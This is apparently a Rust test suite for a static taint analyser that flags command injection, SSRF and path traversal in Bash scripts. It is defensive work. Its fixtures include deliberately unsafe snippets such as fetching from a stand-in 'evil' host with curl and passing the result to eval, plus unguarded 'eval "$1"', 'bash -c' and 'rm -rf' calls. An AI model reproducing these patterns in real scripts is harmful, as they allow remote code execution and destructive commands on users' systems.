use super::*;
use crate::engine::parser::parse_file;
use crate::Language;

fn call(canonical: &str, desc: &str) -> NodeMatcher {
    NodeMatcher::Call {
        canonical: canonical.into(),
        description: desc.into(),
    }
}

fn run(src: &str, spec: &TaintSpec) -> Vec<TaintFinding> {
    let tree = parse_file(src, Language::Bash).expect("parse");
    analyze_tree(tree.root_node(), src, spec, None)
}

fn curl_to_eval() -> TaintSpec {
    TaintSpec {
        sources: vec![call("curl", "$(curl ...)")],
        sinks: vec![call("eval", "eval")],
        sanitizers: vec![],
    }
}

#[test]
fn curl_substitution_to_eval_fires() {
    let src = r#"
out=$(curl http://evil)
eval "$out"
"#;
    let f = run(src, &curl_to_eval());
    assert_eq!(f.len(), 1, "curl -> eval must fire, got {:?}", f);
    assert!(f[0].sink_description.contains("eval"));
}

#[test]
fn curl_to_eval_inside_function_fires() {
    let src = r#"
g() {
  out=$(curl http://evil)
  eval "$out"
}
"#;
    let f = run(src, &curl_to_eval());
    assert_eq!(
        f.len(),
        1,
        "curl -> eval in function must fire, got {:?}",
        f
    );
}

#[test]
fn pipeline_jq_source_to_eval_fires() {
    let src = r#"
data=$(cat | jq -r '.x')
eval "$data"
"#;
    let spec = TaintSpec {
        sources: vec![call("jq", "$(... | jq ...)")],
        sinks: vec![call("eval", "eval")],
        sanitizers: vec![],
    };
    let f = run(src, &spec);
    assert_eq!(f.len(), 1, "jq pipeline -> eval must fire, got {:?}", f);
}

#[test]
fn clean_literal_no_finding() {
    let src = r#"
out="hello"
eval "$out"
"#;
    let f = run(src, &curl_to_eval());
    assert_eq!(f.len(), 0, "literal assignment must not fire");
}

#[test]
fn sanitizer_kills_taint() {
    let src = r#"
raw=$(curl http://evil)
safe=$(realpath "$raw")
eval "$safe"
"#;
    let spec = TaintSpec {
        sources: vec![call("curl", "$(curl ...)")],
        sinks: vec![call("eval", "eval")],
        sanitizers: vec![call("realpath", "realpath")],
    };
    let f = run(src, &spec);
    assert_eq!(
        f.len(),
        0,
        "realpath sanitizer must clear taint, got {:?}",
        f
    );
}

#[test]
fn untainted_variable_near_miss() {
    let src = r#"
out=$(curl http://evil)
safe="ls"
eval "$safe"
"#;
    let f = run(src, &curl_to_eval());
    assert_eq!(f.len(), 0, "eval of a clean variable must not fire");
}

// ── built-in command-injection spec ──────────────────────────────────

#[test]
fn positional_param_to_eval_fires() {
    let src = "eval \"$1\"\n";
    let f = run(src, &command_injection_spec());
    assert_eq!(f.len(), 1, "$1 -> eval must fire, got {:?}", f);
    assert!(f[0].source_description.contains("shell parameter"));
}

#[test]
fn special_param_at_to_bash_c_fires() {
    let src = "bash -c \"$@\"\n";
    let f = run(src, &command_injection_spec());
    assert_eq!(f.len(), 1, "$@ -> bash -c must fire, got {:?}", f);
    assert!(f[0].sink_description.contains("bash"));
}

#[test]
fn read_builtin_to_eval_fires() {
    let src = "read userinput\neval \"$userinput\"\n";
    let f = run(src, &command_injection_spec());
    assert_eq!(f.len(), 1, "read -> eval must fire, got {:?}", f);
    assert!(f[0].source_description.contains("read"));
}

#[test]
fn printf_q_sanitizer_kills_param_taint() {
    let src = "safe=$(printf '%q' \"$1\")\neval \"$safe\"\n";
    let f = run(src, &command_injection_spec());
    assert_eq!(f.len(), 0, "printf %q must sanitize, got {:?}", f);
}

#[test]
fn literal_command_no_finding() {
    let src = "eval \"ls -la\"\n";
    let f = run(src, &command_injection_spec());
    assert_eq!(f.len(), 0, "literal eval must not fire, got {:?}", f);
}
#[test]
fn strict_fail_closed_release_version_guard_sanitizes_ssrf_taint() {
    let src = r#"
VERSION="$1"
if [[ ! "${VERSION}" =~ ^v[0-9]+\.[0-9]+\.[0-9]+(-[0-9A-Za-z][0-9A-Za-z.-]*)?$ ]]; then
echo "invalid release version"
exit 1
fi
BASE_URL="https://github.com/example/releases/download/${VERSION}"
curl --fail "$BASE_URL"
"#;
    let f = run(src, &ssrf_spec());
    assert!(
        f.is_empty(),
        "strict fail-closed release guard must sanitize SSRF flow, got {:?}",
        f
    );
}

#[test]
fn unguarded_release_version_url_reaches_curl() {
    let src = r#"
VERSION="$1"
BASE_URL="https://github.com/example/releases/download/${VERSION}"
curl --fail "$BASE_URL"
"#;
    let f = run(src, &ssrf_spec());
    assert_eq!(
        f.len(),
        1,
        "unguarded release URL must reach curl, got {:?}",
        f
    );
}

#[test]
fn arbitrary_regex_guard_does_not_sanitize_ssrf_taint() {
    let src = r#"
VERSION="$1"
if [[ ! "${VERSION}" =~ ^v.*$ ]]; then
exit 1
fi
BASE_URL="https://github.com/example/releases/download/${VERSION}"
curl --fail "$BASE_URL"
"#;
    let f = run(src, &ssrf_spec());
    assert_eq!(
        f.len(),
        1,
        "an arbitrary regex guard must not sanitize SSRF taint, got {:?}",
        f
    );
}

#[test]
fn release_version_regex_requires_rejection_exit() {
    let src = r#"
VERSION="$1"
if [[ ! "${VERSION}" =~ ^v[0-9]+\.[0-9]+\.[0-9]+(-[0-9A-Za-z][0-9A-Za-z.-]*)?$ ]]; then
echo "invalid release version"
fi
BASE_URL="https://github.com/example/releases/download/${VERSION}"
curl --fail "$BASE_URL"
"#;
    let f = run(src, &ssrf_spec());
    assert_eq!(
        f.len(),
        1,
        "a release regex without a rejection exit must not sanitize taint, got {:?}",
        f
    );
}

#[test]
fn rejected_release_version_branch_remains_tainted() {
    let src = r#"
VERSION="$1"
if [[ ! "${VERSION}" =~ ^v[0-9]+\.[0-9]+\.[0-9]+(-[0-9A-Za-z][0-9A-Za-z.-]*)?$ ]]; then
curl --fail "https://example.invalid/${VERSION}"
exit 1
fi
"#;
    let f = run(src, &ssrf_spec());
    assert_eq!(
        f.len(),
        1,
        "a sink before the rejection exit must retain taint, got {:?}",
        f
    );
}

// ── fail-closed allowlist and fixed-prefix guards (issue #1045) ───────

fn path_findings(src: &str) -> usize {
    run(src, &path_traversal_spec()).len()
}

#[test]
fn literal_helper_arguments_are_position_specific_and_path_only() {
    let script = r#"#!/usr/bin/env bash
show() {
    local name="$1"
    cat "$base/$name"
    cp "$2" dest
}
show a.txt "$input" > output
show "b.txt" "$other"
"#;
    let findings = run(script, &path_traversal_spec());
    assert_eq!(
        findings.iter().map(|f| f.sink_line).collect::<Vec<_>>(),
        [5]
    );
    let command = "#!/bin/bash\nshow() { bash -c \"$1\"; }\nshow fixed\n";
    assert_eq!(run(command, &command_injection_spec()).len(), 1);
    for extra in [
        "show \"$input\" fixed",
        "show *.txt fixed",
        "show",
        "\"$which\" \"$input\"",
        "source helpers.sh",
        "export -f show",
    ] {
        assert_eq!(path_findings(&format!("{script}{extra}\n")), 2, "{extra}");
    }
    assert_eq!(path_findings("show() { cat \"$1\"; }\nshow fixed\n"), 1);
    assert_eq!(
        path_findings("#!/bin/bash\nshow() { shift; cat \"$1\"; }\nshow fixed \"$input\"\n"),
        1
    );
    assert_eq!(
        path_findings("#!/bin/bash\nshow() { cat \"${1:+$2}\"; }\nshow fixed \"$input\"\n"),
        1
    );
}

#[test]
fn helper_cleanup_is_not_dispatch_but_arbitrary_traps_and_dynamic_arguments_are() {
    let src = "#!/bin/bash\nshow() { cat \"$1\"; }\nshow fixed\n";
    assert_eq!(
        path_findings(&format!("{src}trap 'rm -rf \"$tmp\"' EXIT\n")),
        0
    );
    for statement in [
        "trap 'show \"$input\"' EXIT",
        "trap 'rm -rf \"$tmp\"; show \"$input\"' EXIT",
        "show \"$input\"",
    ] {
        assert_eq!(path_findings(&format!("{src}{statement}\n")), 1);
    }
    for statement in [
        r#"TOOL="${1:-cat}""#,
        r#"TOOL="${TOOL:-show}""#,
        r#"TOOL="${TOOL:-$(choose)}""#,
    ] {
        let script = format!("{src}{statement}\n\"$TOOL\" \"$input\"\n");
        let tree = parse_file(&script, Language::Bash).unwrap();
        let mut review = HashMap::new();
        let raw = analyze_with_calls(
            tree.root_node(),
            &script,
            &path_traversal_spec(),
            Some(&mut review),
        );
        assert_eq!(raw.len(), 1);
        assert!(review.is_empty(), "{statement}");
    }
}

#[test]
fn count_options_are_not_paths_but_extra_operands_are() {
    for cmd in ["head -n", "tail -c", "tail --lines", "head --bytes"] {
        assert_eq!(path_findings(&format!("{cmd} \"$1\" fixed\n")), 0);
        assert_eq!(path_findings(&format!("{cmd} \"$1\" \"$2\"\n")), 1);
        assert_eq!(path_findings(&format!("{cmd} $1 fixed\n")), 1);
        assert_eq!(path_findings(&format!("{cmd} \"$@\" fixed\n")), 1);
    }
    assert_eq!(path_findings("tail -- -n \"$1\"\n"), 1);
}

#[test]
fn issue_repro_prefix_guard_clears_path_taint() {
    let src = r#"
remove_scratch() {
  [[ -n "$1" && "$1" == /tmp/scratch/* && "$1" != *..* ]] || return 1
  rm -rf -- "$1"
}
"#;
    assert_eq!(path_findings(src), 0);
}

#[test]
fn issue_repro_literal_case_allowlist_clears_path_taint() {
    let src = r#"
remove_known() {
  case "$1" in
/tmp/scratch/a|/tmp/scratch/b) ;;
*) return 1 ;;
  esac
  rm -rf -- "$1"
}
"#;
    assert_eq!(path_findings(src), 0);
}

#[test]
fn prefix_guard_without_dotdot_rejection_still_reports() {
    let src = "f() {\n  [[ \"$1\" == /tmp/scratch/* ]] || return 1\n  rm -rf -- \"$1\"\n}\n";
    assert_eq!(path_findings(src), 1, "/tmp/scratch/../../etc escapes");
}

#[test]
fn prefix_guard_forms_clear_path_taint() {
    for guard in [
        "if [[ \"$1\" != /tmp/scratch/* || \"$1\" == *..* ]]; then exit 1; fi",
        "[[ \"$1\" == \"/tmp/scratch/\"* && \"$1\" != *..* ]] || { echo bad; exit 1; }",
        "case \"$1\" in *..*) exit 1 ;; /tmp/scratch/*) ;; *) exit 1 ;; esac",
        "[[ ! ( \"$1\" != /tmp/scratch/* || \"$1\" == *..* ) ]] || return 1",
    ] {
        let src = format!("f() {{\n  {guard}\n  rm -- \"$1\"\n}}\n");
        assert_eq!(path_findings(&src), 0, "{guard}");
    }
}

#[test]
fn weak_or_unsafe_prefixes_still_report() {
    for guard in [
        // no trailing slash: /tmp/scratch-evil/x passes
        "[[ \"$1\" == /tmp/scratch* && \"$1\" != *..* ]] || return 1",
        // relative prefix
        "[[ \"$1\" == scratch/* && \"$1\" != *..* ]] || return 1",
        // a prefix held in a variable can itself be attacker-controlled
        "[[ \"$1\" == \"$BASE\"/* && \"$1\" != *..* ]] || return 1",
        // `||` of a prefix and anything else proves nothing
        "[[ \"$1\" == /tmp/scratch/* || -n \"$1\" ]] || return 1",
        // the reject branch does not stop execution
        "[[ \"$1\" == /tmp/scratch/* && \"$1\" != *..* ]] || echo bad",
        // a quoted glob matches only the literal text
        "[[ \"$1\" == \"/tmp/scratch/*\" ]] || return 1; [[ \"$1\" != *..* ]] || return 1",
    ] {
        let src = format!("f() {{\n  {guard}\n  rm -- \"$1\"\n}}\n");
        let expected = usize::from(!guard.contains("\"/tmp/scratch/*\""));
        assert_eq!(path_findings(&src), expected, "{guard}");
    }
}

#[test]
fn guard_inside_a_branch_or_subshell_does_not_clear() {
    for body in [
        "if [ -n \"$X\" ]; then\n    [[ \"$1\" == /tmp/s/* && \"$1\" != *..* ]] || return 1\n  fi",
        "( [[ \"$1\" == /tmp/s/* && \"$1\" != *..* ]] || exit 1 )",
    ] {
        let src = format!("f() {{\n  {body}\n  rm -- \"$1\"\n}}\n");
        assert_eq!(path_findings(&src), 1, "{body}");
    }
}

#[test]
fn guard_does_not_survive_shift_or_reassignment() {
    let shift = "f() {\n  [[ \"$1\" == /tmp/s/* && \"$1\" != *..* ]] || return 1\n  shift\n  rm -- \"$1\"\n}\n";
    assert_eq!(path_findings(shift), 1);
    let reassigned = "f() {\n  p=\"$1\"\n  [[ \"$p\" == /tmp/s/* && \"$p\" != *..* ]] || return 1\n  p=\"$2\"\n  rm -- \"$p\"\n}\n";
    assert_eq!(path_findings(reassigned), 1);
    // guarding a copy leaves the original positional parameter tainted
    let other = "f() {\n  p=\"$1\"\n  [[ \"$p\" == /tmp/s/* && \"$p\" != *..* ]] || return 1\n  rm -- \"$1\"\n}\n";
    assert_eq!(path_findings(other), 1);
}

#[test]
fn case_without_rejecting_default_or_with_glob_arm_still_reports() {
    for case in [
        "case \"$1\" in a|b) ;; esac",
        "case \"$1\" in a|b) ;; *) echo no ;; esac",
        "case \"$1\" in a|b*) ;; *) return 1 ;; esac",
        "case \"$1\" in a) ;;& *) return 1 ;; esac",
    ] {
        let src = format!("f() {{\n  {case}\n  rm -- \"$1\"\n}}\n");
        assert_eq!(path_findings(&src), 1, "{case}");
    }
}

#[test]
fn literal_allowlist_clears_command_injection_but_prefix_does_not() {
    let literal = "f() {\n  case \"$1\" in start|stop) ;; *) exit 1 ;; esac\n  eval \"$1\"\n}\n";
    assert!(run(literal, &command_injection_spec()).is_empty());
    let prefix =
        "f() {\n  [[ \"$1\" == /opt/app/* && \"$1\" != *..* ]] || exit 1\n  eval \"$1\"\n}\n";
    assert_eq!(run(prefix, &command_injection_spec()).len(), 1);
}

#[test]
fn url_prefix_and_literal_allowlist_clear_ssrf() {
    let case =
        "f() {\n  case \"$1\" in https://example.com/*) ;; *) exit 1 ;; esac\n  curl \"$1\"\n}\n";
    assert!(run(case, &ssrf_spec()).is_empty());
    let literal = "f() {\n  case \"$1\" in https://a.test/x|https://b.test/y) ;; *) exit 1 ;; esac\n  curl \"$1\"\n}\n";
    assert!(run(literal, &ssrf_spec()).is_empty());
    let test = "[[ \"$1\" == https://example.com/* ]] || exit 1\ncurl \"$1\"\n";
    assert!(run(test, &ssrf_spec()).is_empty());
}

#[test]
fn weak_url_prefixes_still_report_ssrf() {
    for pat in [
        "https://example.com*",
        "https://example.com/*|https://*",
        "https://*",
        "http*",
    ] {
        let src =
            format!("f() {{\n  case \"$1\" in {pat}) ;; *) exit 1 ;; esac\n  curl \"$1\"\n}}\n");
        assert_eq!(run(&src, &ssrf_spec()).len(), 1, "{pat}");
    }
    // a path prefix is not a host restriction
    let src = "f() {\n  [[ \"$1\" == /tmp/x/* && \"$1\" != *..* ]] || exit 1\n  curl \"$1\"\n}\n";
    assert_eq!(run(src, &ssrf_spec()).len(), 1);
}

// ── realpath / readlink -f followed by a fixed-prefix check (#1045 item 3) ──

#[test]
fn realpath_then_prefix_check_clears_path_taint() {
    for src in [
        "f() {\n  p=$(realpath -- \"$1\")\n  case \"$p\" in /safe/dir/*) ;; *) return 1 ;; esac\n  rm -- \"$p\"\n}\n",
        "f() {\n  p=$(realpath -- \"$1\")\n  [[ \"$p\" == /safe/* ]] || return 1\n  rm -- \"$p\"\n}\n",
        "f() {\n  local p\n  p=\"$(readlink -f -- \"$1\")\"\n  [[ \"$p\" == /safe/* ]] || exit 1\n  cat \"$p\"\n}\n",
        "f() {\n  local p=$(readlink -f \"$1\")\n  if [[ \"$p\" != /safe/* ]]; then exit 1; fi\n  cp \"$p\" /tmp/out\n}\n",
        "f() {\n  p=`realpath -m \"$1\"` || return 1\n  [[ \"$p\" == /safe/* ]] || return 1\n  rm -- \"$p\"\n}\n",
        "f() {\n  p=$(readlink -fq \"$1\")\n  [[ \"$p\" == /safe/* ]] || return 1\n  rm -- \"$p\"\n}\n",
        "p=$(realpath \"$1\")\n[[ \"$p\" == /safe/* ]] || exit 1\nrm -- \"$p\"\n",
    ] {
        assert_eq!(path_findings(src), 0, "{src}");
    }
}

#[test]
fn a_stderr_redirect_to_dev_null_keeps_the_resolved_path() {
    for src in [
        "f() {\n  p=$(realpath -- \"$1\" 2>/dev/null)\n  [[ \"$p\" == /safe/* ]] || return 1\n  rm -- \"$p\"\n}\n",
        "f() {\n  p=$(readlink -f -- \"$1\" 2> /dev/null) || return 1\n  case \"$p\" in /safe/*) ;; *) return 1 ;; esac\n  cat -- \"$p\"\n}\n",
        "f() {\n  local p=$(realpath -m \"$1\" 2>>/dev/null)\n  [[ \"$p\" == /safe/* ]] || exit 1\n  cp -- \"$p\" /tmp/out\n}\n",
        "f() {\n  p=$(readlink -f -- \"$1\" 2>'/dev/null')\n  [[ \"$p\" == /safe/* ]] || return 1\n  rm -- \"$p\"\n}\n",
    ] {
        assert_eq!(path_findings(src), 0, "{src}");
    }
}

#[test]
fn a_non_devnull_or_stdout_redirect_does_not_keep_the_resolved_path() {
    for redirect in [
        ">/dev/null",
        "2>&1",
        "1>/dev/null 2>/dev/null",
        "&>/dev/null",
        "2>&-",
        "2>/dev/stdout",
        "2>/dev/fd/1",
        "2> >(cat)",
        "2>/tmp/err",
        "2>/dev/null \"$2\"",
    ] {
        let src = format!(
            "f() {{\n  p=$(realpath -- \"$1\" {redirect})\n  [[ \"$p\" == /safe/* ]] || return 1\n  rm -- \"$p\"\n}}\n"
        );
        assert_eq!(path_findings(&src), 1, "{redirect}");
    }
    let leading = "f() {\n  p=$(>/dev/null realpath -- \"$1\" 2>/dev/null)\n  [[ \"$p\" == /safe/* ]] || return 1\n  rm -- \"$p\"\n}\n";
    assert_eq!(path_findings(leading), 1);
}

#[test]
fn realpath_without_a_prefix_check_still_reports() {
    for src in [
        "f() {\n  p=$(realpath -- \"$1\")\n  rm -- \"$p\"\n}\n",
        "f() {\n  p=$(readlink -f \"$1\")\n  rm -- \"$p\"\n}\n",
    ] {
        assert_eq!(path_findings(src), 1, "{src}");
    }
}

#[test]
fn realpath_with_the_check_on_another_variable_still_reports() {
    for src in [
        "f() {\n  p=$(realpath -- \"$1\")\n  [[ \"$q\" == /safe/* ]] || return 1\n  rm -- \"$p\"\n}\n",
        "f() {\n  p=$(realpath -- \"$1\")\n  [[ \"$1\" == /safe/* ]] || return 1\n  rm -- \"$1\"\n}\n",
    ] {
        assert_eq!(path_findings(src), 1, "{src}");
    }
}

#[test]
fn non_anchored_or_weak_checks_on_a_resolved_path_still_report() {
    for guard in [
        // substring, not a prefix
        "[[ \"$p\" == *safe/dir/* ]] || return 1",
        "[[ \"$p\" == *\"/safe/\"* ]] || return 1",
        "[[ \"$p\" =~ /safe/ ]] || return 1",
        "case \"$p\" in */safe/*) ;; *) return 1 ;; esac",
        // no trailing slash: /safe-evil/x passes
        "[[ \"$p\" == /safe* ]] || return 1",
        // the prefix sits in a variable
        "[[ \"$p\" == \"$BASE\"/* ]] || return 1",
        // the reject branch does not stop
        "[[ \"$p\" == /safe/* ]] || echo bad",
    ] {
        let src = format!("f() {{\n  p=$(realpath -- \"$1\")\n  {guard}\n  rm -- \"$p\"\n}}\n");
        assert_eq!(path_findings(&src), 1, "{guard}");
    }
}

#[test]
fn readlink_without_canonicalize_or_with_rewritten_output_still_reports() {
    for resolver in [
        // follows one link only, and `..` stays
        "readlink \"$1\"",
        "readlink -- \"$1\"",
        "readlink -n \"$1\"",
        // lexical only: a symlink inside the prefix still escapes
        "realpath -s \"$1\"",
        "realpath --no-symlinks \"$1\"",
        // relative output cannot match an absolute prefix and is not a proof
        "realpath --relative-to=/ \"$1\"",
        // two operands, a pipeline and an unknown command
        "realpath \"$1\" \"$2\"",
        "realpath \"$1\" | head -n1",
        "dirname \"$1\"",
    ] {
        let src = format!(
            "f() {{\n  p=$({resolver})\n  [[ \"$p\" == /safe/* ]] || return 1\n  rm -- \"$p\"\n}}\n"
        );
        assert_eq!(path_findings(&src), 1, "{resolver}");
    }
    // text around the substitution is not the resolver's output
    let prefixed = "f() {\n  p=\"x$(realpath \"$1\")\"\n  [[ \"$p\" == /safe/* ]] || return 1\n  rm -- \"$p\"\n}\n";
    assert_eq!(path_findings(prefixed), 1);
}

#[test]
fn a_resolved_path_is_forgotten_after_another_write() {
    for between in [
        "p=\"$2\"",
        "p=\"$p/../x\"",
        "read -r p",
        "if [ -n \"$X\" ]; then p=\"$2\"; fi",
        "for p in \"$2\"; do :; done",
    ] {
        let src = format!(
            "f() {{\n  p=$(realpath -- \"$1\")\n  {between}\n  [[ \"$p\" == /safe/* ]] || return 1\n  rm -- \"$p\"\n}}\n"
        );
        assert_eq!(path_findings(&src), 1, "{between}");
    }
    // an assignment in one branch is not proof that every path resolved
    let conditional = "f() {\n  if [ -n \"$X\" ]; then p=$(realpath -- \"$1\"); else p=\"$1\"; fi\n  [[ \"$p\" == /safe/* ]] || return 1\n  rm -- \"$p\"\n}\n";
    assert_eq!(path_findings(conditional), 1);
    let reverse = "f() {\n  if [ -n \"$X\" ]; then p=\"$1\"; else p=$(realpath -- \"$1\"); fi\n  [[ \"$p\" == /safe/* ]] || return 1\n  rm -- \"$p\"\n}\n";
    assert_eq!(path_findings(reverse), 1);
}

#[test]
fn a_resolved_path_prefix_never_clears_command_execution_or_ssrf() {
    let eval =
        "f() {\n  p=$(realpath -- \"$1\")\n  [[ \"$p\" == /safe/* ]] || exit 1\n  eval \"$p\"\n}\n";
    assert_eq!(run(eval, &command_injection_spec()).len(), 1);
    let url =
        "f() {\n  p=$(realpath -- \"$1\")\n  [[ \"$p\" == /safe/* ]] || exit 1\n  curl \"$p\"\n}\n";
    assert_eq!(run(url, &ssrf_spec()).len(), 1);
}

#[test]
fn printf_sanitizes_only_single_percent_q_for_command_injection() {
    assert_eq!(
        run(
            "x=$(printf '%q' \"$1\"); eval \"$x\"",
            &command_injection_spec()
        )
        .len(),
        0
    );
    assert_eq!(
        run(
            "x=$(printf '%s' \"$1\"); eval \"$x\"",
            &command_injection_spec()
        )
        .len(),
        1
    );
    assert_eq!(
        run(
            "x=$(printf '%q %s' \"ok\" \"$1\"); eval \"$x\"",
            &command_injection_spec()
        )
        .len(),
        1
    );
    assert_eq!(
        run(
            "x=$(printf '%q' \"ok\"; echo \"$1\"); eval \"$x\"",
            &command_injection_spec()
        )
        .len(),
        1
    );
    assert_eq!(
        run("x=$(printf '%q' \"$1\"); curl \"$x\"", &ssrf_spec()).len(),
        1
    );
    assert_eq!(path_findings("x=$(printf '%q' \"$1\"); cat \"$x\""), 1);
}
